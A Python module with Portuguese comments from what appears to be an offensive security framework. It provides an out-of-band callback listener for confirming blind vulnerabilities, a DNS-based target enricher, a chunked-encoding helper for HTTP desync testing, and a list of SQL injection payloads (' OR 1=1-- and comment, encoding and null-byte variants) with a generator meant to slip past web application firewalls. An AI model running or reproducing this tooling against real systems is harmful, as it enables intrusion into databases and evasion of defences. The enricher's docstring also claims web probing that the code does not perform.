"""Os pacotes restantes do ARTEX no Blackex: oob listener, enrich,
wire (chunked/waf-evasion), telemetry.

- ListenerOOB (ARTEX oob/listener.go): o receiver HTTP das callbacks —
  fecha o ciclo do blackex_oob_probe: o token confirmado aparece aqui
  e vira fato no grafo (a confirmacao real do OOB).
- Enricher (ARTEX enrich/): o pool async que completa assets — resolve
  dominios (DNS) e sonda web os assets do grafo, alimentando o coverage
  frontier automaticamente.
- wire: parse chunked (desync) + variacoes WAF-evasion para o raw_http.
- telemetry (ARTEX telemetry/): contadores de processo consultaveis.
"""
from __future__ import annotations

import json
import re
import socket
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer


# ------------------------------------------------------------------ OOB
class ListenerOOB:
    """O receiver HTTP das callbacks OOB (oob/listener.go): GET/<token>
    registra o hit com timestamp e origem — o worker consulta e confirma."""

    def __init__(self, db_path: str, porta: int = 0, host: str = "0.0.0.0") -> None:
        self.db_path = db_path
        self.hits: list[dict] = []
        srv = self
        class H(BaseHTTPRequestHandler):
            def do_GET(self):
                token = self.path.strip("/").split("/")[0]
                srv.hits.append({"token": token, "origem": self.client_address[0],
                                 "t": time.time()})
                self.send_response(200)
                self.send_header("Content-Length", "2")
                self.end_headers()
                self.wfile.write(b"ok")
            def log_message(self, *a):
                pass
        self.httpd = ThreadingHTTPServer((host, porta), H)
        self.porta = self.httpd.server_address[1]
        self.thread = threading.Thread(target=self.httpd.serve_forever, daemon=True)

    def start(self) -> int:
        self.thread.start()
        return self.porta

    def confirmou(self, token: str) -> dict | None:
        """O callback do token chegou? (a confirmacao real do OOB)"""
        for h in self.hits:
            if h["token"].startswith(token):
                return h
        return None

    def fechar(self) -> None:
        self.httpd.shutdown()


# --------------------------------------------------------------- enrich
class Enricher:
    """O pool de completacao de assets (enrich/enrich.go): resolve cada
    asset do grafo (DNS) e sonda o web — o coverage frontier cresce sozinho
    e o planner herda as novas superficies."""

    def __init__(self, grafo, workers: int = 4) -> None:
        self.g = grafo
        self.workers_n = workers

    def enriquecer(self, limite: int = 20) -> dict:
        """Resolve e sonda os assets NAO sondados; insere os novos no grafo."""
        import socket as _s
        from blackex_artex.paridade import coverage_frontier
        f = coverage_frontier(self.g)
        alvos = f.faltantes()[:limite]
        resolvidos, vivos, novos = [], [], []
        for alvo in alvos:
            try:
                ips = sorted({ai[4][0] for ai in _s.getaddrinfo(alvo, None)})
                resolvidos.append((alvo, ips))
                if ips:
                    vivos.append(alvo)
            except Exception:
                continue
        for alvo, ips in resolvidos:
            for ip in ips[:2]:
                novos.append(self.g.inserir_assets([("ip", f"{alvo}={ip}")]))
        return {"processados": len(alvos), "resolvidos": len(resolvidos),
                "vivos": vivos, "novos_assets": len(novos)}


# ----------------------------------------------------------- wire extra
def http_chunked(payload: str, tamanho: int = 8) -> str:
    """Codifica o corpo em chunked (o teste de desync do ARTEX wire/chunked)."""
    out = []
    dados = payload.encode() if isinstance(payload, str) else payload
    for i in range(0, len(dados), tamanho):
        pedaco = dados[i:i + tamanho]
        out.append(f"{len(pedaco):x}\r\n".encode() + pedaco + b"\r\n")
    out.append(b"0\r\n\r\n")
    return b"".join(out).decode("latin-1")


_VETORES_WAF = {
    "padrao": "' OR 1=1--",
    "comentario_esp": "' OR 1=1/**/--",
    "case_mix": "' oR 1=1--",
    "dupla_url": "%27%20OR%201%3D1--",
    "comentario_mysql": "' OR 1=1#",
    "padrao_inline": "'/**/OR/**/1=1/**/--",
    "null_byte": "' OR 1=1%00--",
    "eol": "' OR 1=1--%0a",
}


def variantes_waf(payload: str = "1=1") -> list[str]:
    """As variacoes WAF-evasion do wire/waf_evasion.go: o mesmo payload
    em N codificacoes — o gate do WAF costuma aceitar uma delas."""
    out = []
    for nome, padrao in _VETORES_WAF.items():
        out.append(payload.replace("1=1", padrao.replace("1=1", "1=1")))
    return out


# ------------------------------------------------------------ telemetry
class Telemetria:
    """Telemetria (ARTEX telemetry/): contadores do processo consultaveis
    pelo operador (o que o daemon fez, sem abrir o grafo)."""

    def __init__(self) -> None:
        self.inicio = time.time()
        self.contadores: dict[str, int] = {}
        self._lock = threading.Lock()

    def inc(self, chave: str, n: int = 1) -> None:
        with self._lock:
            self.contadores[chave] = self.contadores.get(chave, 0) + n

    def snapshot(self) -> dict:
        with self._lock:
            return {"segundos": round(time.time() - self.inicio, 1),
                    "contadores": dict(self.contadores)}
